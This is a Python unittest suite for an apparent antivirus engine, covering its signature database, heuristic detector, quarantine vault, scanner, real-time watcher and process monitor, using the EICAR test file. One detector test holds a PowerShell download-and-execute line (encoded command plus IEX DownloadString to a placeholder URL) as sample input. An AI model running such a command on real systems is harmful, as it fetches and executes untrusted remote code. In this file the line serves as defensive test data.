"""Headless tests for the engine. Run with: python -m unittest discover -s tests -v"""

from __future__ import annotations

import os
import stat
import sys
import tempfile
import time
import unittest
from pathlib import Path

APP_DIR = Path(__file__).resolve().parent.parent
if str(APP_DIR) not in sys.path:
    sys.path.insert(0, str(APP_DIR))

from config import MAX_SCAN_FILES
from core.detector import Detector, entropy, sha256_file
from core.process_monitor import ProcessMonitor
from core.quarantine import QuarantineError, QuarantineManager
from core.realtime import RealtimeProtection
from core.scanner import ScanEngine
from database.db_manager import DatabaseManager, parse_signature_text

EICAR = (b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
EICAR_SHA256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"


class AppTestCase(unittest.TestCase):
    """Each test gets its own database, vault and scratch directory."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="vigil-test-")
        self.root = Path(self._tmp.name)
        self.workspace = self.root / "files"
        self.workspace.mkdir()
        self.database = DatabaseManager(self.root / "vigil.db")
        self.vault = QuarantineManager(self.database, self.root / "quarantine", self.root / "key.bin")
        self.detector = Detector(self.database)

    def tearDown(self) -> None:
        self.database.close()
        for path in self.workspace.rglob("*"):
            try:
                os.chmod(path, stat.S_IWRITE | stat.S_IREAD)
            except OSError:
                pass
        self._tmp.cleanup()

    # ------------------------------------------------------------------ helpers

    def write(self, name: str, payload: bytes) -> Path:
        path = self.workspace / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(payload)
        return path


class DatabaseTests(AppTestCase):
    def test_signature_insert_and_lookup(self) -> None:
        self.assertTrue(self.database.add_signature(EICAR_SHA256, "EICAR-Test-File"))
        signature = self.database.lookup_signature(EICAR_SHA256.upper())
        self.assertIsNotNone(signature)
        self.assertEqual(signature.name, "EICAR-Test-File")
        self.assertEqual(self.database.signature_count(), 1)

    def test_duplicate_signature_is_ignored(self) -> None:
        self.assertTrue(self.database.add_signature(EICAR_SHA256, "first"))
        self.assertFalse(self.database.add_signature(EICAR_SHA256, "second"))
        self.assertEqual(self.database.signature_count(), 1)

    def test_invalid_digest_is_rejected(self) -> None:
        with self.assertRaises(ValueError):
            self.database.add_signature("not-a-hash", "bad")

    def test_whitelist_matches_directories_and_files(self) -> None:
        folder = self.workspace / "keep"
        folder.mkdir()
        file_path = self.write("keep/tool.exe", b"MZ")
        self.database.add_whitelist(folder, "dir")
        self.database.add_whitelist(file_path, "file")
        self.assertTrue(self.database.is_whitelisted(folder / "inner" / "anything.bin"))
        self.assertTrue(self.database.is_whitelisted(file_path))
        self.assertFalse(self.database.is_whitelisted(self.workspace / "other.bin"))

    def test_statistics_track_scans_and_detections(self) -> None:
        log_id = self.database.start_scan_log("quick", "test")
        self.database.finish_scan_log(log_id, files_scanned=12, threats=2)
        self.database.log_detection(self.workspace / "x", "YARA match", "malicious", "quarantined")
        stats = self.database.statistics()
        self.assertEqual(stats["scans"], 1)
        self.assertEqual(stats["files_scanned"], 12)
        self.assertEqual(stats["detections"], 1)

    def test_signature_text_parsing_accepts_json_and_csv(self) -> None:
        json_text = '{"entries": [{"sha256": "' + EICAR_SHA256 + '", "name": "FromJson"}]}'
        rows = parse_signature_text(json_text, "json")
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0].name, "FromJson")

        csv_text = f"# comment\n{EICAR_SHA256},FromCsv,malicious\nbadline\n"
        rows = parse_signature_text(csv_text, "csv")
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0].source, "csv")


class DetectorTests(AppTestCase):
    def test_hash_matches_known_eicar_digest(self) -> None:
        path = self.write("eicar.com", EICAR)
        self.assertEqual(sha256_file(path), EICAR_SHA256)

    def test_signature_layer_flags_eicar(self) -> None:
        self.database.add_signature(EICAR_SHA256, "EICAR-Test-File")
        detection = self.detector.analyze(self.write("eicar.com", EICAR))
        self.assertIsNotNone(detection)
        self.assertEqual(detection.severity, "malicious")
        self.assertIn("signature", detection.methods)

    def test_double_extension_is_suspicious(self) -> None:
        detection = self.detector.analyze(self.write("invoice.pdf.exe", b"MZ" + b"\x00" * 2048))
        self.assertIsNotNone(detection)
        self.assertIn("double extension", detection.summary)

    def test_high_entropy_is_flagged(self) -> None:
        payload = os.urandom(64 * 1024)
        self.assertGreater(entropy(payload), 7.5)
        detection = self.detector.analyze(self.write("blob.bin", payload))
        self.assertIsNotNone(detection)
        self.assertIn("entropy", detection.summary)

    def test_clean_text_file_is_not_flagged(self) -> None:
        path = self.write("notes.txt", b"ordinary notes about nothing in particular\n" * 200)
        self.assertIsNone(self.detector.analyze(path))

    def test_script_marker_is_detected(self) -> None:
        payload = b'powershell -EncodedCommand "SQBFAFgA" ; IEX (New-Object Net.WebClient).DownloadString("http://x")'
        detection = self.detector.analyze(self.write("run.ps1", payload))
        self.assertIsNotNone(detection)
        self.assertIn("script", detection.summary.lower())

    def test_empty_file_is_ignored(self) -> None:
        self.assertIsNone(self.detector.analyze(self.write("empty.bin", b"")))


class QuarantineTests(AppTestCase):
    def test_round_trip_restores_identical_bytes(self) -> None:
        payload = EICAR * 4
        path = self.write("threat.com", payload)
        record = self.vault.quarantine(path, "Signature match: EICAR-Test-File", EICAR_SHA256)
        self.assertFalse(path.exists())
        stored = self.vault.stored_path(record)
        self.assertTrue(stored.exists())
        self.assertNotIn(b"EICAR-STANDARD", stored.read_bytes())

        restored = self.vault.restore(record.id)
        self.assertEqual(restored, path)
        self.assertEqual(path.read_bytes(), payload)
        self.assertEqual(self.database.quarantine_count(), 0)

    def test_entry_metadata_is_recorded(self) -> None:
        path = self.write("sample.bin", b"data" * 100)
        record = self.vault.quarantine(path, "heuristic", None)
        listed = self.database.list_quarantine()
        self.assertEqual(len(listed), 1)
        self.assertEqual(listed[0].id, record.id)
        self.assertEqual(listed[0].size, 400)
        self.assertEqual(listed[0].original_path, path)

    def test_delete_removes_file_and_row(self) -> None:
        path = self.write("gone.bin", b"x" * 64)
        record = self.vault.quarantine(path, "test", None)
        self.vault.delete(record.id)
        self.assertEqual(self.database.quarantine_count(), 0)
        self.assertFalse(self.vault.stored_path(record).exists())

    def test_purge_empties_the_vault(self) -> None:
        for index in range(3):
            self.vault.quarantine(self.write(f"m{index}.bin", b"z" * 32), "test", None)
        self.assertEqual(self.vault.purge(), 3)
        self.assertEqual(self.database.quarantine_count(), 0)
        self.assertEqual(list(self.vault.directory.glob("*.qtn")), [])

    def test_restore_refuses_to_clobber_without_permission(self) -> None:
        path = self.write("dup.bin", b"one")
        record = self.vault.quarantine(path, "test", None)
        path.write_bytes(b"two")
        with self.assertRaises(QuarantineError):
            self.vault.restore(record.id)
        self.assertEqual(path.read_bytes(), b"two")
        self.vault.restore(record.id, overwrite=True)
        self.assertEqual(path.read_bytes(), b"one")


class ScannerTests(AppTestCase):
    def test_scan_finds_and_quarantines_malicious_file(self) -> None:
        self.database.add_signature(EICAR_SHA256, "EICAR-Test-File")
        self.write("eicar.com", EICAR)
        self.write("clean.txt", b"nothing to see")
        engine = ScanEngine(self.database, self.detector, self.vault)

        detections = []
        result = engine.run(
            "custom",
            [self.workspace],
            on_detection=lambda detection, action: detections.append((detection, action)),
        )
        self.assertEqual(result.scanned, 2)
        self.assertEqual(result.threats, 1)
        self.assertEqual(len(detections), 1)
        self.assertEqual(detections[0][1], "quarantined")
        self.assertFalse((self.workspace / "eicar.com").exists())
        self.assertEqual(self.database.quarantine_count(), 1)

    def test_scan_records_history(self) -> None:
        engine = ScanEngine(self.database, self.detector, self.vault)
        engine.run("quick", [self.workspace])
        logs = self.database.recent_scans()
        self.assertEqual(len(logs), 1)
        self.assertEqual(logs[0].mode, "quick")
        self.assertEqual(logs[0].status, "completed")

    def test_whitelisted_paths_are_skipped(self) -> None:
        self.database.add_signature(EICAR_SHA256, "EICAR-Test-File")
        self.write("eicar.com", EICAR)
        self.database.add_whitelist(self.workspace / "eicar.com", "file")
        engine = ScanEngine(self.database, self.detector, self.vault)
        result = engine.run("custom", [self.workspace])
        self.assertEqual(result.threats, 0)
        self.assertEqual(result.skipped, 1)
        self.assertTrue((self.workspace / "eicar.com").exists())

    def test_stop_midway_is_honoured(self) -> None:
        for index in range(60):
            self.write(f"f{index:02d}.bin", b"x" * 512)
        engine = ScanEngine(self.database, self.detector, self.vault, workers=2)

        def stop_after_first(scanned: int, total: int, current: str) -> None:
            if scanned == 1:
                engine.stop()

        result = engine.run("custom", [self.workspace], on_progress=stop_after_first)
        self.assertTrue(result.stopped)
        self.assertLess(result.scanned, 60)
        logs = self.database.recent_scans()
        self.assertEqual(logs[0].status, "stopped")

    def test_pause_then_resume_completes(self) -> None:
        self.write("a.bin", b"x" * 1024)
        engine = ScanEngine(self.database, self.detector, self.vault, workers=1)
        engine.pause()  # no-op while idle
        result = engine.run("custom", [self.workspace])
        self.assertEqual(result.scanned, 1)

    def test_permission_error_is_recorded_not_raised(self) -> None:
        if hasattr(os, "geteuid") and os.geteuid() == 0:
            self.skipTest("root ignores file modes, so the permission path cannot be exercised")
        locked = self.write("locked.bin", b"secret")
        os.chmod(locked, 0)
        if os.access(locked, os.R_OK):  # unusual umask or ACLs
            self.skipTest("file is still readable in this environment")
        engine = ScanEngine(self.database, self.detector, self.vault)
        result = engine.run("custom", [self.workspace])
        self.assertTrue(result.errors, "the unreadable file should be reported")
        self.assertEqual(result.threats, 0)
        self.assertTrue(any("Permission denied" in error for error in result.errors))

    def test_file_count_guard_exists(self) -> None:
        self.assertGreater(MAX_SCAN_FILES, 0)


class RealtimeTests(AppTestCase):
    def test_new_file_is_quarantined(self) -> None:
        self.database.add_signature(EICAR_SHA256, "EICAR-Test-File")
        seen: list[tuple[str, str]] = []
        protection = RealtimeProtection(
            self.database,
            self.detector,
            self.vault,
            [self.workspace],
            on_threat=lambda detection, action: seen.append((str(detection.path), action)),
        )
        protection.start()
        try:
            target = self.workspace / "dropped.com"
            target.write_bytes(EICAR)
            deadline = time.monotonic() + 15
            while time.monotonic() < deadline and not seen:
                time.sleep(0.2)
        finally:
            protection.stop()
        self.assertTrue(seen, "watcher did not report the file")
        self.assertEqual(seen[0][1], "quarantined")
        self.assertFalse(target.exists())
        self.assertEqual(self.database.quarantine_count(), 1)

    def test_clean_file_is_left_alone(self) -> None:
        protection = RealtimeProtection(self.database, self.detector, self.vault, [self.workspace])
        protection.start()
        try:
            target = self.workspace / "harmless.txt"
            target.write_bytes(b"just text\n")
            time.sleep(3)
        finally:
            protection.stop()
        self.assertTrue(target.exists())


class ProcessMonitorTests(unittest.TestCase):
    def test_snapshot_contains_this_process(self) -> None:
        monitor = ProcessMonitor()
        rows = monitor.snapshot(200)
        self.assertTrue(rows)
        pids = {row["pid"] for row in rows}
        self.assertIn(os.getpid(), pids)

    def test_scan_once_returns_a_list(self) -> None:
        monitor = ProcessMonitor()
        self.assertIsInstance(monitor.scan_once(), list)


if __name__ == "__main__":
    unittest.main(verbosity=2)
